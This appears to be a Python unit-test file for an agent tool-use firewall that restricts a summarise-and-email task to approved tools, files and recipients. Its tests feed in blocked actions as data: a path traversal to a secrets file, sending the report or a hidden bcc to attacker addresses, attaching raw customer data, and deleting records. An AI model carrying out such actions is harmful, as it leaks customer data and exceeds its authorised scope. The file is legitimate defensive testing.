import unittest
from firewall import Firewall

CONTRACT = {
    "task": "summarise_and_email_manager",
    "allowed_tools": ["read_records", "generate_report", "send_report"],
    "allowed_files": ["customers.csv"],
    "allowed_recipients": ["manager@example.com"],
    "allow_raw_attachment": False,
}
BOSS = "manager@example.com"


class FirewallTests(unittest.TestCase):
    def setUp(self):
        self.calls = []
        tools = {n: (lambda n=n: lambda **a: self.calls.append(n))()
                 for n in ("read_records", "generate_report", "send_report", "delete_records")}
        self.fw = Firewall(CONTRACT, tools)
        self.fw.labels = {"report-1": "report", "customers.csv": "raw"}

    def allowed(self, tool, args):
        self.assertTrue(self.fw.execute(tool, args)["allowed"])
        self.assertEqual(self.calls, [tool])

    def blocked(self, tool, args):
        self.assertFalse(self.fw.execute(tool, args)["allowed"])
        self.assertEqual(self.calls, [])   # proof the tool never ran

    def test_read(self):
        self.allowed("read_records", {"file": "customers.csv"})

    def test_send_to_manager(self):
        self.allowed("send_report", {"recipient": BOSS, "attachment": "report-1"})

    def test_delete(self):
        self.blocked("delete_records", {"file": "customers.csv"})

    def test_other_file(self):
        self.blocked("read_records", {"file": "../secrets.txt"})

    def test_wrong_recipient(self):
        self.blocked("send_report", {"recipient": "attacker@evil.example", "attachment": "report-1"})

    def test_raw_attachment(self):
        self.blocked("send_report", {"recipient": BOSS, "attachment": "customers.csv"})

    def test_hidden_bcc(self):
        self.blocked("send_report", {"recipient": BOSS, "attachment": "report-1", "bcc": "x@evil.example"})

    def test_unknown_attachment(self):
        self.blocked("send_report", {"recipient": BOSS, "attachment": "dump.zip"})

    def test_bad_types(self):
        self.blocked("read_records", {"file": ["customers.csv"]})


if __name__ == "__main__":
    unittest.main()
